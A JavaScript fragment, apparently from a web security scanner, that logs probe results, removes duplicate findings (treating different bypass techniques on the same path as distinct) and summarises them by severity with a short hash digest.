      await ctx.ledger.log('probe', {
        check: name,
        target: result.url || argsByCheck.url,
        ok: result.ok,
        findings: (result.findings || []).length,
      })
    }
  }
  const findings = results.flatMap((r) => r.findings || [])
  return { results, findings: dedupeFindings(findings) }
}

export function dedupeFindings(findings = []) {
  const map = new Map()
  for (const f of findings) {
    // technique 参与去重：同一个 /admin 的不同绕过手法是不同证据，不能合并成一条。
    const technique = f.evidence?.technique || ''
    const key = `${f.check}|${f.target}|${f.parameter}|${technique}`
    const prev = map.get(key)
    if (!prev) map.set(key, f)
    else if (prev.confidence !== 'confirmed' && f.confidence === 'confirmed') map.set(key, f)
  }
  return [...map.values()]
}

export function summarizeFindings(findings = []) {
  const bySeverity = {}
  for (const f of findings) bySeverity[f.severity] = (bySeverity[f.severity] || 0) + 1
  return {
    total: findings.length,
    bySeverity,
    checks: unique(findings.map((f) => f.check)),
    digest: sha256(JSON.stringify(findings.map((f) => f.id).sort())).slice(0, 16),
  }
}